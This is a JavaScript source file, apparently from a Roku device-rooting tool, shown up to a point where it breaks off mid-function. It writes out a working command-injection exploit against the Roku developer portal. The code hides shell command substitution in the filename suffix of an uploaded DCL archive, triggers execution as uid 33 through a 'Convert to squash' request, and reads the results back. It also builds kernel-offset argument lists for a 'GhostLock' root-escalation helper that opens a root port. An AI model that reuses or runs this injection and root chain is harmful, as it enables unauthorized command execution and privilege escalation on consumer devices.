// portal_dcl.js - experimental dev-portal DCL command injection (uid 33,
// legacy dev-portal path observed on the old Telstra TV 2 and still present
// in Roku OS 16.1.4) + validated GhostLock root chain (root_orch3) and
// optional best-effort manager/SSH handoff.
// The portal injection core is target-agnostic; the current GhostLock helper,
// offsets and strict gate are validated only for target 3930br-16.1.4.1227.
// Future validated targets can reuse the portal core without loosening the gate.
//
// Security: only generated/whitelisted helper commands are accepted; no user
// text is interpolated into the portal filename suffix. The DCL placeholder
// archive is generated locally (no third-party binaries/assets). The portal
// password is never logged. The command suffix stays <= 117 chars; '/' paths
// are encoded with the validated ${S} trick (S=first char of PWD, '/').
import { unzipSync, zipSync } from 'fflate';
import {
  md5, utf8Encode, utf8Decode, base64ToBytes, bytesToBase64, concatBytes,
  formatBytes, latin1Decode, asBytes,
} from './bytes.js';
import { httpSend, responseText } from './http.js';
import { parseDigestChallenge, buildDigestAuthorization, getWwwAuthenticate, randomCnonce } from './digest.js';
import { buildMultipart } from './multipart.js';
import { t } from './i18n.js';
import { matchTargets, modelMatchesTarget, targetModelIds } from './kernels.js';
import { targetEnvFromTarget, isHex32, validateDerivedTarget } from './payload.js';
import { evaluateMethodRouting, deviceOsVersion } from './method_routing.js';

export const DCL_MAX_SUFFIX = 117;
export const DCL_PLACEHOLDER_SIZE = 4 * 1024 * 1024;
export const ROKU161_ROOT_METHOD = 'dev-portal-dcl-ghostlock';
export const ROKU161_TARGET_ID = '3930br-16.1.4.1227';
export const ROKU161_V3_TARGET_ID = '4200x-16.1.4.1227';
export const ROKU161_ROOT_PORT = 23230;
export const ROKU161_BUILD = 'AEH.14E01227A';
export const ROKU161_HELPER_V2 = 'roku161_root_orch3.arm';
export const ROKU161_HELPER_V3 = 'roku161_root_orch3_v3.arm';
export function portalHelperName(target) {
  const rc = target?.root_chain || {};
  if (rc.helper) return String(rc.helper);
  return Number(target?.ghostlock_version) === 3 ? ROKU161_HELPER_V3 : ROKU161_HELPER_V2;
}

const SAFE_COMMAND_RE = /^[A-Za-z0-9 _./:-]+$/;
const HEX_ADDR_RE = /^0x[0-9a-fA-F]{1,8}$/;
const FIXED_MTIME = new Date('2026-12-31T00:00:00Z');

function sleep(ms) { return new Promise((r) => setTimeout(r, ms)); }
function nowMs() { return Date.now(); }
function defaultLogger() {}

/** Random lowercase alphanumeric tag (used in portal filenames). */
export function randomDclTag(len = 5, rng = Math.random) {
  const alphabet = 'abcdefghijklmnopqrstuvwxyz0123456789';
  let out = '';
  for (let i = 0; i < len; i++) out += alphabet[Math.floor(rng() * alphabet.length) % alphabet.length];
  return out;
}

/**
 * Build the validated portal filename suffix:
 *   dcl_X$(S=${PWD%${PWD#?}};(<command with '/' -> ${S}>)>pkgs${S}out 2>&1)
 * Rejects unsafe characters and suffixes > DCL_MAX_SUFFIX (117).
 */
export function buildDclCommandSuffix(command, { prefix = 'dcl_X', maxLen = DCL_MAX_SUFFIX } = {}) {
  const cmd = String(command ?? '').trim();
  if (!cmd || !SAFE_COMMAND_RE.test(cmd)) throw Object.assign(new Error(t('r161ErrUnsafeCommand')), { code: 'UNSAFE_COMMAND' });
  if (!prefix || /[^A-Za-z0-9_]/.test(prefix)) throw Object.assign(new Error(t('r161ErrUnsafeCommand')), { code: 'UNSAFE_COMMAND' });
  const encoded = cmd.replace(/\//g, '${S}');
  const suffix = prefix + '$(S=${PWD%${PWD#?}};(' + encoded + ')>pkgs${S}out 2>&1)';
  if (suffix.length > maxLen) {
    throw Object.assign(new Error(t('r161ErrSuffixLong', { len: suffix.length, max: maxLen })), { code: 'SUFFIX_TOO_LONG', len: suffix.length });
  }
  return suffix;
}

export function parseDclPortalMessages(html) {
  const raw = String(html ?? '');
  const messages = [];
  for (const m of raw.matchAll(/<font[^>]*color\s*=\s*["']?red["']?[^>]*>([\s\S]*?)<\/font>/gi)) {
    const txt = m[1].replace(/<[^>]+>/g, ' ').replace(/&nbsp;/gi, ' ').replace(/&amp;/gi, '&').replace(/\s+/g, ' ').trim();
    if (txt) messages.push(txt);
  }
  const text = raw.replace(/<script[\s\S]*?<\/script>/gi, ' ').replace(/<style[\s\S]*?<\/style>/gi, ' ')
    .replace(/<[^>]+>/g, ' ').replace(/&nbsp;/gi, ' ').replace(/&amp;/gi, '&').replace(/\s+/g, ' ').trim();
  return { messages, text };
}

export function isDclInstallAccepted(html) {
  const { messages, text } = parseDclPortalMessages(html);
  const low = (messages.join(' ') + ' ' + text).toLowerCase();
  if (/invalid\s+action|install(ation)?\s+fail|failed\s+to\s+install|access\s+denied/.test(low)) return false;
  return /install\s+success|successfully\s+installed|identical\s+to\s+previous\s+version|component\s+library\s+received|bytes\s+stored/.test(low);
}

export function isDclInstallUncertain(html) {
  const { messages, text } = parseDclPortalMessages(html);
  return /timeout|results?\s+unknown/i.test(messages.join(' ') + ' ' + text);
}

/** Own valid DCL/component-library archive (4 MiB placeholder data.bin). */
const placeholderCache = new Map();
export function buildPlaceholderDclZip({ dataSize = DCL_PLACEHOLDER_SIZE } = {}) {
  const key = String(dataSize);
  if (placeholderCache.has(key)) return placeholderCache.get(key);
  const manifest = utf8Encode('title=MiragemDevLib\nmajor_version=1\nminor_version=0\nbuild_version=1\nsg_component_libs_provided=MiragemDevLibComp\n');
  const main = utf8Encode('sub Main()\nend sub\n');
  const data = new Uint8Array(dataSize);
  const pattern = utf8Encode('MIRAGEM-DCL-PLACEHOLDER\n');
  for (let off = 0; off < data.length; off += pattern.length) data.set(pattern.subarray(0, Math.min(pattern.length, data.length - off)), off);
  const files = {
    manifest: [manifest, { mtime: FIXED_MTIME, attrs: (0o100000 | 0o644) << 16 }],
    'source/main.brs': [main, { mtime: FIXED_MTIME, attrs: (0o100000 | 0o644) << 16 }],
    'data.bin': [data, { mtime: FIXED_MTIME, attrs: (0o100000 | 0o644) << 16 }],
  };
  const zip = zipSync(files, { level: 6 });
  placeholderCache.set(key, zip);
  return zip;
}

/** DCL archive with our placeholder plus extra files {name: {data, mode}}. */
export function buildDclZip(extraFiles = {}, { dataSize = DCL_PLACEHOLDER_SIZE } = {}) {
  const manifest = utf8Encode('title=MiragemDevLib\nmajor_version=1\nminor_version=0\nbuild_version=1\nsg_component_libs_provided=MiragemDevLibComp\n');
  const main = utf8Encode('sub Main()\nend sub\n');
  const data = new Uint8Array(dataSize);
  const pattern = utf8Encode('MIRAGEM-DCL-PLACEHOLDER\n');
  for (let off = 0; off < data.length; off += pattern.length) data.set(pattern.subarray(0, Math.min(pattern.length, data.length - off)), off);
  const files = {
    manifest: [manifest, { mtime: FIXED_MTIME, attrs: (0o100000 | 0o644) << 16 }],
    'source/main.brs': [main, { mtime: FIXED_MTIME, attrs: (0o100000 | 0o644) << 16 }],
    'data.bin': [data, { mtime: FIXED_MTIME, attrs: (0o100000 | 0o644) << 16 }],
  };
  for (const [name, entry] of Object.entries(extraFiles || {})) {
    if (!name || name.includes('..') || name.startsWith('/')) throw new Error(t('r161ErrUnsafeCommand'));
    const raw = entry && entry.data !== undefined ? entry.data : entry;
    const bytes = asBytes(raw);
    const mode = entry && entry.mode ? entry.mode : 0o644;
    files[name] = [bytes, { mtime: FIXED_MTIME, attrs: (0o100000 | mode) << 16 }];
  }
  return zipSync(files, { level: 6 });
}

/** HTTP Digest session with cached challenge (no password in logs). */
export class PortalDclSession {
  constructor(transport, { host, portalPort = 80, username = 'rokudev', password = '', onLog = defaultLogger, onStep = null, signal = null } = {}) {
    this.transport = transport;
    this.host = host;
    this.portalPort = Number(portalPort) || 80;
    this.username = username || 'rokudev';
    this.password = password == null ? '' : String(password);
    this.baseUrl = `http://${host}${this.portalPort !== 80 ? ':' + this.portalPort : ''}`;
    this.challenge = null;
    this.nc = 0;
    this.cnonce = '';
    this.onLog = onLog || defaultLogger;
    this.onStep = onStep;
    this.signal = signal;
    this.noAuth = false;
  }

  _checkAbort() {
    if (this.signal && this.signal.aborted) throw Object.assign(new Error(t('portalErrCancelled')), { cancelled: true });
  }

  async ensureChallenge({ timeoutMs = 6000 } = {}) {
    if (this.challenge) return this.challenge;
    this._checkAbort();
    const r = await httpSend(this.transport, { method: 'GET', url: `${this.baseUrl}/plugin_install`, timeoutMs });
    if (r.status === 401) {
      const ch = parseDigestChallenge(getWwwAuthenticate(r.headers));
      if (!ch) throw new Error(t('probeErrNoDigest'));
      this.challenge = ch;
      this.nc = 0;
      this.cnonce = randomCnonce();
      return ch;
    }
    if (r.status >= 200 && r.status < 400) { this.noAuth = true; return null; }
    throw new Error(t('portalErrHttp', { status: r.status }));
  }

  async request({ method = 'POST', path = '/plugin_install', headers = {}, body = undefined, timeoutMs = 30000, maxBytes = 8 * 1024 * 1024 } = {}) {
    const url = `${this.baseUrl}${path}`;
    const methodUp = String(method).toUpperCase();
    for (let attempt = 1; attempt <= 3; attempt++) {
      this._checkAbort();
      const h = { ...headers };
      if (this.challenge) {
        this.nc++;
        h.Authorization = buildDigestAuthorization({
          username: this.username, password: this.password, method: methodUp, uri: path,
          challenge: this.challenge, nc: this.nc, cnonce: this.cnonce,
        });
      }
      if (typeof this.onStep === 'function') this.onStep({ method: methodUp, path, attempt });
      const resp = await httpSend(this.transport, { method: methodUp, url, headers: h, body, timeoutMs, maxBytes });
      if (resp.status === 401 && attempt < 3) {
        const next = parseDigestChallenge(getWwwAuthenticate(resp.headers));
        if (next) { this.challenge = next; this.nc = 0; this.cnonce = randomCnonce(); continue; }
      }
      return { response: resp, authenticated: !!this.challenge && resp.status !== 401, attempts: attempt };
    }
    throw new Error(t('portalErrDigest401'));
  }
}

/** Upload a DCL archive with mysubmit=InstallLib_<suffix> (suffix may inject a command). */
export async function uploadDclArchive(session, zipBytes, suffix, {
  filename = 'miragem-dcl.zip', retries = 4, timeoutMs = 30000, onLog = defaultLogger, sleepMs = 600,
} = {}) {
  if (!suffix || String(suffix).length > DCL_MAX_SUFFIX) throw Object.assign(new Error(t('r161ErrSuffixLong', { len: String(suffix || '').length, max: DCL_MAX_SUFFIX })), { code: 'SUFFIX_TOO_LONG' });
  const zip = asBytes(zipBytes);
  const mp = buildMultipart({
    fields: [{ name: 'mysubmit', value: 'InstallLib_' + suffix }],
    file: { field: 'archive', filename, contentType: 'application/octet-stream', data: zip },
  });
  let last = null;
  for (let attempt = 1; attempt <= retries; attempt++) {
    try {
      const r = await session.request({
        method: 'POST', path: '/plugin_install',
        headers: { 'Content-Type': mp.contentType, 'Content-Length': String(mp.size), Connection: 'close' },
        body: mp.body, timeoutMs, maxBytes: 4 * 1024 * 1024,
      });
      const html = responseText(r.response);
      last = { status: r.response.status, html };
      if (r.response.status === 401) throw Object.assign(new Error(t('portalErrDigest401')), { kind: 'auth' });
      if (r.response.status < 200 || r.response.status >= 300) throw new Error(t('portalErrHttp', { status: r.response.status }));
      const ok = isDclInstallAccepted(html) && !isDclInstallUncertain(html);
      if (ok) {
        onLog(t('r161LogUploadOk', { attempt, bytes: zip.length }), 'ok');
        return { ok: true, status: r.response.status, html, messages: parseDclPortalMessages(html).messages };
      }
      const msgs = parseDclPortalMessages(html).messages.join(' | ').slice(0, 240);
      onLog(t('r161LogUploadRetry', { attempt, msg: msgs || `HTTP ${r.response.status}` }), 'warn');
    } catch (e) {
      if (e.kind === 'auth') throw e;
      onLog(t('r161LogUploadRetry', { attempt, msg: e.message || String(e) }), 'warn');
      if (attempt === retries) throw e;
    }
    if (attempt < retries) await sleep(sleepMs);
  }
  if (last && isDclInstallAccepted(last.html)) {
    onLog(t('r161LogUploadUncertain'), 'warn');
    return { ok: true, status: last.status, html: last.html, messages: parseDclPortalMessages(last.html).messages, uncertain: true };
  }
  throw new Error(t('r161ErrUploadFailed'));
}

/** POST /plugin_install mysubmit=Convert to squash (executes injected filename as uid 33). */
export async function convertDclToSquash(session, { timeoutMs = 15000, retries = 1, onLog = defaultLogger, sleepMs = 700 } = {}) {
  const mp = buildMultipart({ fields: [
    { name: 'mysubmit', value: 'Convert to squash' },
    { name: 'app_type', value: 'dcl' },
    { name: 'filename', value: '' },
  ] });
  let lastErr = null;
  for (let attempt = 1; attempt <= Math.max(1, retries); attempt++) {
    try {
      const r = await session.request({
        method: 'POST', path: '/plugin_install',
        headers: { 'Content-Type': mp.contentType, 'Content-Length': String(mp.size), Connection: 'close' },
        body: mp.body, timeoutMs, maxBytes: 4 * 1024 * 1024,
      });
      const html = responseText(r.response);
      if (r.response.status < 200 || r.response.status >= 300) {
        throw new Error(t('portalErrHttp', { status: r.response.status }));
      }
      return { ok: true, status: r.response.status, html, messages: parseDclPortalMessages(html).messages };
    } catch (e) {
      lastErr = e;
      const isTimeout = /timeout|timed out|abort/i.test(String(e.message || e));
      onLog(t('r161LogConvertError', { attempt, err: isTimeout ? t('r161TimeoutWord') : (e.message || String(e)).slice(0, 160) }), 'warn');
      if (attempt < retries) await sleep(sleepMs);
      if (isTimeout) return { ok: false, timeout: true, error: e.message || String(e), messages: [] };
    }
  }
  return { ok: false, error: lastErr?.message || t('r161ErrConvertFailed'), messages: [] };
}

export async function fetchDclOut(session, { timeoutMs = 6000, retries = 3, sleepMs = 250, onLog = defaultLogger } = {}) {
  let lastErr = null;
  for (let attempt = 1; attempt <= retries; attempt++) {
    try {
      const r = await session.request({ method: 'GET', path: '/pkgs/out', timeoutMs, maxBytes: 1024 * 1024 });
      if (r.response.status === 404) return '';
      if (r.response.status < 200 || r.response.status >= 300) throw new Error(t('portalErrHttp', { status: r.response.status }));
      return responseText(r.response);
    } catch (e) {
      lastErr = e;
      onLog(t('r161LogOutRetry', { attempt, err: (e.message || String(e)).slice(0, 120) }), 'dim');
      if (attempt < retries) await sleep(sleepMs);
    }
  }
  throw lastErr || new Error(t('r161ErrOutFailed'));
}

/** One bounded uid-33 command via portal filename command substitution. */
export async function runDclCommand(session, command, {
  convertTimeoutMs = 12000, convertRetries = 1, outRetries = 3, onLog = defaultLogger, sleepMs = 250, skipUpload = false,
} = {}) {
  const suffix = buildDclCommandSuffix(command);
  if (!skipUpload) {
    await uploadDclArchive(session, buildPlaceholderDclZip(), suffix, { onLog, timeoutMs: 20000 });
  }
  const conv = await convertDclToSquash(session, { timeoutMs: convertTimeoutMs, retries: convertRetries, onLog });
  await sleep(sleepMs);
  const output = await fetchDclOut(session, { retries: outRetries, onLog, sleepMs });
  return { ok: true, suffix, output, convert: conv, messages: conv.messages || [] };
}

function hexArg(value, name) {
  const s = String(value ?? '').trim();
  if (!HEX_ADDR_RE.test(s)) throw new Error(t('r161ErrTargetInvalid', { reason: `root_chain/${name}` }));
  const n = parseInt(s, 16) >>> 0;
  if (n < 0xc0000000) throw new Error(t('r161ErrTargetInvalid', { reason: `root_chain/${name}` }));
  return '0x' + n.toString(16);
}

/**
 * Checagem fail-closed dos campos necessarios para aplicar root via portal.
 * Retorna missing/errors/validated; alvo derivado so e aceito no opt-in explicito.
 */
export function validatePortalRootTarget(target) {
  const missing = [], errors = [], warnings = [];
  if (!target || typeof target !== 'object') return { ok: false, missing: ['target'], errors, warnings, validated: false };
  const v = validateDerivedTarget(target);
  missing.push(...(v.missing || []));
  errors.push(...(v.errors || []));
  const rc = target.root_chain || {};
  if (!isHex32(rc.init_uts_ns)) missing.push('root_chain.init_uts_ns');
  if (!isHex32(rc.task_comm_offset)) missing.push('root_chain.task_comm_offset');
  if (!rc.helper_md5 || !/^[0-9a-f]{32}$/i.test(String(rc.helper_md5))) missing.push('root_chain.helper_md5');
  if (!Number.isInteger(rc.root_port) || rc.root_port < 1024 || rc.root_port > 65535) missing.push('root_chain.root_port');
  const glv = Number(target.ghostlock_version);
  if (glv === 3) {
    const helper = String(rc.helper || '');
    if (helper && helper !== ROKU161_HELPER_V3) errors.push('root_chain.helper v3 invalido');
    if (rc.impl && String(rc.impl) !== 'root_orch3_v3') errors.push('root_chain.impl v3 invalido');
    if (rc.v_rq !== undefined && rc.v_rq !== null && String(rc.v_rq) !== 'TODO' && !isHex32(rc.v_rq)) missing.push('root_chain.v_rq');
    if (!Number.isInteger(target.plist_iov) || !Number.isInteger(target.plist_addr_off) || !Number.isInteger(target.plist_namelen)) {
      missing.push('plist_layout');
    }
  } else if (glv === 2 && rc.helper && String(rc.helper) !== ROKU161_HELPER_V2) {
    errors.push('root_chain.helper v2 invalido');
  }
  if (Array.isArray(target._todos) && target._todos.length) {
    for (const x of target._todos) if (x && x.field) missing.push(`todo.${x.field}`);
  }
  if (Array.isArray(target._todo) && target._todo.length) missing.push('_todo');
  const validated = !!(
    !target.unvalidated && !target._draft && !target._unverified && !rc.unvalidated &&
    Array.isArray(target.verified) && target.verified.includes('root')
  );
  if (!validated) warnings.push('unvalidated_derived_target');
  const outMissing = [...new Set(missing)];
  const outErrors = [...new Set(errors)];
  return { ok: outMissing.length === 0 && outErrors.length === 0, missing: outMissing, errors: outErrors, warnings, validated };
}

/** Target lookup + strict fail-closed gate (validated target in kernels.json). */
export function matchRoku161Device(meta, kernelsDoc, { acceptUnvalidated = false } = {}) {
  const targets = kernelsDoc?.targets || [];
  const candidates = targets.filter((x) => x && x.root_method === ROKU161_ROOT_METHOD && x.parsejson_uaf === 'patched');
  const reasons = [];
  if (!candidates.length) return { ok: false, target: null, reason: 'target_absent' };
  for (const target of candidates) {
    const rc = target.root_chain || {};
    const isDerived = target.unvalidated === true || target._draft === true || target._unverified === true || rc.unvalidated === true;
    if (isDerived && !acceptUnvalidated) { reasons.push('unvalidated_target'); continue; }
    if (!acceptUnvalidated) {
      if (!Array.isArray(target.verified) || !target.verified.includes('root')) { reasons.push('not_validated'); continue; }
      const readiness = validatePortalRootTarget(target);
      if (!readiness.ok) { reasons.push('root_chain_incomplete'); continue; }
    }
    if (target.hidden !== true || target.experimental !== true || target.unofficial !== true) { reasons.push('target_flags'); continue; }
    const summary = meta || {};
    const osVersion = String(summary.osVersion || summary.os || summary.softwareVersion || '');
    const swBuild = String(summary.softwareBuild || '');
    const buildNumber = String(summary.buildNumber || summary.buildInfo || '');
    const osm = /^(\d+\.\d+\.\d+)(?:\.(\d+))?/.exec(String(target.os || ''));
    const targetBase = osm ? osm[1] : '';
    const targetCode = osm && osm[2] ? osm[2] : '';
    if (osVersion && targetBase && !(osVersion === targetBase || osVersion.startsWith(targetBase + '.'))) { reasons.push('os'); continue; }
    if (swBuild && targetCode && swBuild !== targetCode) { reasons.push('software_build'); continue; }
    if (!buildNumber || !(buildNumber === target.build || buildNumber.startsWith(target.build + '_'))) { reasons.push('build'); continue; }
    if (summary.kernel && !String(summary.kernel).includes(target.kernel)) { reasons.push('kernel'); continue; }
    if (summary.arch && !/arm/i.test(String(summary.arch))) { reasons.push('arch'); continue; }
    if (!modelMatchesTarget(summary, target, { fullBuildMatch: true })) { reasons.push('model'); continue; }
    const fullMeta = {
      kernel: summary.kernel || target.kernel, arch: summary.arch || target.arch,
      os: osVersion || targetBase, softwareBuild: swBuild || targetCode,
      buildInfo: buildNumber, buildNumber,
      model: summary.model || '', hw: summary.hw || summary.hardware || '',
      modelNumber: summary.modelNumber || summary.model_number || '',
      modelName: summary.modelName || summary.model_name || '',
      friendlyModelName: summary.friendlyModelName || '',
      modelDisplayName: summary.modelDisplayName || summary.modelDisplay || '',
      model_ids: summary.model_ids || summary.modelIds || [],
    };
    const match = matchTargets(fullMeta, { targets: [target] });
    if (!match.matched.length) { reasons.push('match'); continue; }
    if (acceptUnvalidated) {
      const readiness = validatePortalRootTarget(target);
      if (!readiness.ok) { reasons.push('root_chain_incomplete'); continue; }
    }
    return { ok: true, target, checks: match.best.checks, reason: '', unvalidated: isDerived };
  }
  return { ok: false, target: null, reason: [...new Set(reasons)].join(',') || 'no_match' };
}

/** Best-effort match of a hidden unvalidated portal target (still requires explicit opt-in). */
export function matchPortalUnvalidatedCandidate(meta, kernelsDoc) {
  const m = matchRoku161Device(meta, kernelsDoc, { acceptUnvalidated: true });
  return m.ok && m.target ? m : { ok: false, target: null, reason: m.reason || 'no_match' };
}

/**
 * Generic method routing for a device (pure): 16.1+ auto-selects portal,
 * pre-16.1 offers both; strict GhostLock root only when the validated target
 * gate matches. Portal generic probe is allowed on any device with dev portal.
 */
export function evaluatePortalRouting(meta, kernelsDoc) {
  const m = meta || {};
  const doc = kernelsDoc || { targets: [] };
  const gate = matchRoku161Device(m, doc);
  let effective = m;
  if (!deviceOsVersion(effective) && gate.ok && gate.target) {
    effective = { ...effective, softwareVersion: String(gate.target.os || '').split('.').slice(0, 3).join('.') };
  }
  if (!deviceOsVersion(effective)) {
    const build = String(m.buildNumber || m.buildInfo || m.build || '');
    if (build) {
      const bt = (doc.targets || []).find((x) => x && x.parsejson_uaf === 'patched' && x.build && (build === x.build || build.startsWith(x.build + '_') || build.includes(x.build)));
      if (bt) effective = { ...effective, softwareVersion: String(bt.os || '').split('.').slice(0, 3).join('.') };
    }
  }
  const routing = evaluateMethodRouting(effective, {
    portalRootValidated: gate.ok,
    portalRootTargetId: gate.target?.id || null,
    portalRootReason: gate.reason || '',
  });
  const unvalidatedMatch = gate.ok ? { ok: false, target: null } : matchPortalUnvalidatedCandidate(effective, doc);
  return { ...routing, target: gate.target || null, gate, candidate: unvalidatedMatch.ok ? unvalidatedMatch.target : null };
}

/** Fixed read-only-ish diagnostic commands for the generic uid-33 portal probe. */
export const PORTAL_PROBE_COMMANDS = [
  { id: 'id', command: 'busybox id' },
  { id: 'pwd', command: 'busybox pwd' },
  { id: 'uname', command: 'busybox uname -a' },
  { id: 'incoming', command: 'busybox ls -la /incoming' },
  { id: 'build', command: 'busybox cat /etc/build-info' },
];

/**
 * Generic dev-portal DCL probe on any Roku with dev mode/portal access:
 * proves uid 33 command execution and collects basic diagnostics. NEVER
 * uploads/runs root_orch3 or any target-specific GhostLock helper/offset.
 */
export async function runPortalDclProbe(transport, {
  host, portalPort = 80, username = 'rokudev', password = '',
  onLog = defaultLogger, onStage = () => {}, signal = null, commands = PORTAL_PROBE_COMMANDS,
} = {}) {
  const logs = [];
  const t0 = nowMs();
  const log = (msg, level = 'info') => { const e = { t: nowMs() - t0, level, msg }; logs.push(e); try { onLog(msg, level, e); } catch { /* ignore */ } };
  const stage = (s) => { try { onStage(s); } catch { /* ignore */ } };
  const result = { ok: false, authenticated: false, uid33: false, uid: '', outputs: [], commands: [], logs, error: '' };
  try {
    if (!host) throw new Error(t('portalErrNoHost'));
    const pass = password == null ? '' : String(password);
    if (!pass) throw new Error(t('digestPassRequired'));
    const list = Array.isArray(commands) && commands.length ? commands : PORTAL_PROBE_COMMANDS;
    const session = new PortalDclSession(transport, { host, portalPort, username, password: pass, onLog: log, signal });
    stage('auth');
    log(t('r161LogPortalAuth'), 'dim');
    await session.ensureChallenge();
    result.authenticated = true;
    log(t('r161LogProbeStart'), 'info');
    stage('probe');
    for (const item of list) {
      if (signal && signal.aborted) throw Object.assign(new Error(t('portalErrCancelled')), { cancelled: true });
      const id = String(item.id || item.command || '?');
      const command = String(item.command || '');
      let output = '';
      let ok = false;
      try {
        const r = await runDclCommand(session, command, { onLog: log, convertTimeoutMs: 10000, convertRetries: 2, outRetries: 3 });
        output = String(r.output || '').trim();
        ok = true;
      } catch (e) {
        output = `ERRO: ${e.message || String(e)}`;
      }
      result.commands.push({ id, command, ok, output });
      log(t('r161LogProbeCmd', { cmd: command, out: output.slice(0, 240) || '—' }), ok ? 'dim' : 'warn');
      if (id === 'id' || /busybox\s+id\b/.test(command)) {
        result.uid33 = /uid=33\b/.test(output) || /www-data/.test(output);
        const m = /uid=(\d+)/.exec(output);
        if (m) result.uid = m[1];
      }
    }
    result.outputs = result.commands.map((x) => ({ id: x.id, output: x.output }));
    result.ok = result.authenticated && result.commands.some((x) => x.id === 'id' && x.ok);
    if (result.ok && result.uid33) log(t('r161LogProbeOk'), 'ok');
    else if (result.ok) log(t('r161LogProbeDone'), 'warn');
    else throw new Error(t('r161ErrProbeFailed'));
    stage('done');
    return result;
  } catch (e) {
    result.error = e.message || String(e);
    log(t('r161LogProbeFail', { err: result.error }), 'error');
    return result;
  }
}

export function roku161RootArgsV3(target) {
  const rc = target?.root_chain;
  const off = target?.offsets || {};
  if (!rc || !off) throw new Error(t('r161ErrTargetInvalid', { reason: 'root_chain/offsets' }));
  if (!Number.isInteger(rc.root_port) || rc.root_port < 1024 || rc.root_port > 65535) throw new Error(t('r161ErrTargetInvalid', { reason: 'root_chain/root_port' }));
  const parseU32 = (value, name) => {
    const s = String(value ?? '').trim();
    if (!/^0x[0-9a-fA-F]{1,8}$/.test(s)) throw new Error(t('r161ErrTargetInvalid', { reason: `root_chain/${name}` }));
    return parseInt(s, 16) >>> 0;
  };
  const smallOff = (value, name) => {
    const s = String(value ?? '').trim();
    if (!/^0x[0-9a-fA-F]{1,8}$/.test(s) && !/^\d+$/.test(s)) throw new Error(t('r161ErrTargetInvalid', { reason: `root_chain/${name}` }));
    const n = /^0x/i.test(s) ? parseInt(s, 16) : parseInt(s, 10);
    if (!Number.isFinite(n) || n < 0x40 || n > 0x10000 || (n & 3)) throw new Error(t('r161ErrTargetInvalid', { reason: `root_chain/${name}` }));
    return n >>> 0;
  };
  const intField = (v, name, lo, hi) => {
    const n = Number(v);
    if (!Number.isInteger(n) || n < lo || n > hi) throw new Error(t('r161ErrTargetInvalid', { reason: name }));
    return n;
  };
  const pIov = intField(target.plist_iov, 'plist_iov', 0, 8);
  const pAddr = intField(target.plist_addr_off, 'plist_addr_off', 8, 16);
  const pLen = intField(target.plist_namelen, 'plist_namelen', (0x10 - pAddr) + 4, 128);
  if (pAddr + pLen > 0x28 || 0x0c - pAddr < 0) throw new Error(t('r161ErrTargetInvalid', { reason: 'plist_layout' }));
  const pcpuAddr = parseU32(off.__per_cpu_offset, '__per_cpu_offset');
  if (pcpuAddr < 0xc0000004) throw new Error(t('r161ErrTargetInvalid', { reason: 'root_chain/__per_cpu_offset' }));
  const rqCurr = smallOff(off.rq_curr ?? '0x464', 'rq_curr');
  let vRq = '0x0';
  const vRaw = String(rc.v_rq ?? '').trim();
  if (vRaw && vRaw !== 'TODO' && vRaw !== '0' && vRaw !== '0x0') vRq = hexArg(vRaw, 'v_rq');
  const expectKernel = String(target.kernel ?? '').trim();
  const expectBuild = String(target.build ?? '').trim();
  if (!/^[A-Za-z0-9._-]+$/.test(expectKernel)) throw new Error(t('r161ErrTargetInvalid', { reason: 'kernel' }));
  if (!/^[A-Za-z0-9._-]+$/.test(expectBuild)) throw new Error(t('r161ErrTargetInvalid', { reason: 'build' }));
  return [
    String(pIov), String(pAddr), String(pLen),
    hexArg(off.init_nsproxy, 'init_nsproxy'),
    hexArg(off.init_cred, 'init_cred'),
    hexArg(off.init_fs, 'init_fs'),
    hexArg(rc.init_uts_ns, 'init_uts_ns'),
    vRq,
    hexArg(off.runqueues, 'runqueues'),
    '0x' + ((pcpuAddr - 4) >>> 0).toString(16),
    '0x' + (rqCurr >>> 0).toString(16),
    hexArg(off.init_task, 'init_task'),
    '0x' + smallOff(off.task_fs, 'task_fs').toString(16),
    '0x' + smallOff(off.task_real_cred, 'task_real_cred').toString(16),
    '0x' + smallOff(off.task_cred, 'task_cred').toString(16),
    '0x' + smallOff(rc.task_comm_offset, 'task_comm_offset').toString(16),
    String(rc.root_port),
    expectKernel,
    expectBuild,
  ];
}

export function roku161RootArgs(target) {
  if (Number(target?.ghostlock_version) === 3) return roku161RootArgsV3(target);
  const rc = target?.root_chain;
  const off = target?.offsets || {};
  if (!rc || !off) throw new Error(t('r161ErrTargetInvalid', { reason: 'root_chain/offsets' }));
  if (!Number.isInteger(rc.root_port) || rc.root_port < 1024 || rc.root_port > 65535) throw new Error(t('r161ErrTargetInvalid', { reason: 'root_chain/root_port' }));
  const parseU32 = (value, name) => {
    const s = String(value ?? '').trim();
    if (!/^0x[0-9a-fA-F]{1,8}$/.test(s)) throw new Error(t('r161ErrTargetInvalid', { reason: `root_chain/${name}` }));
    return parseInt(s, 16) >>> 0;
  };
  const smallOff = (value, name) => {
    const s = String(value ?? '').trim();
    if (!/^0x[0-9a-fA-F]{1,8}$/.test(s) && !/^\d+$/.test(s)) throw new Error(t('r161ErrTargetInvalid', { reason: `root_chain/${name}` }));
    const n = /^0x/i.test(s) ? parseInt(s, 16) : parseInt(s, 10);
    if (!Number.isFinite(n) || n < 0x40 || n > 0x10000 || (n & 3)) throw new Error(t('r161ErrTargetInvalid', { reason: `root_chain/${name}` }));
    return n >>> 0;
  };
  const pcpuAddr = parseU32(off.__per_cpu_offset, '__per_cpu_offset');
  if (pcpuAddr < 0xc0000004) throw new Error(t('r161ErrTargetInvalid', { reason: 'root_chain/__per_cpu_offset' }));
  const rqCurr = smallOff(off.rq_curr ?? '0x4a8', 'rq_curr');
  let vRq = '0x0';
  if (rc.v_rq !== undefined && rc.v_rq !== null && rc.v_rq !== 'TODO') vRq = hexArg(rc.v_rq, 'v_rq');
  return [
    hexArg(off.init_nsproxy, 'init_nsproxy'),
    hexArg(off.init_cred, 'init_cred'),
    hexArg(off.init_fs, 'init_fs'),
    hexArg(rc.init_uts_ns, 'init_uts_ns'),
    hexArg(off.panic_on_oops, 'panic_on_oops'),
    vRq,
    hexArg(off.runqueues, 'runqueues'),
    '0x' + ((pcpuAddr - 4) >>> 0).toString(16),
    '0x' + (rqCurr >>> 0).toString(16),
    hexArg(off.init_task, 'init_task'),
    '0x' + smallOff(off.task_fs, 'task_fs').toString(16),
    '0x' + smallOff(off.task_real_cred, 'task_real_cred').toString(16),
    '0x' + smallOff(off.task_cred, 'task_cred').toString(16),
    '0x' + smallOff(rc.task_comm_offset, 'task_comm_offset').toString(16),
    String(rc.root_port),
  ];
}

export function verifyRoku161Helper(target, helperBytes) {
  const expected = String(target?.root_chain?.helper_md5 || '').toLowerCase();
  if (!helperBytes || !helperBytes.length) throw new Error(t('r161ErrHelperMissing'));
  const got = md5(helperBytes);
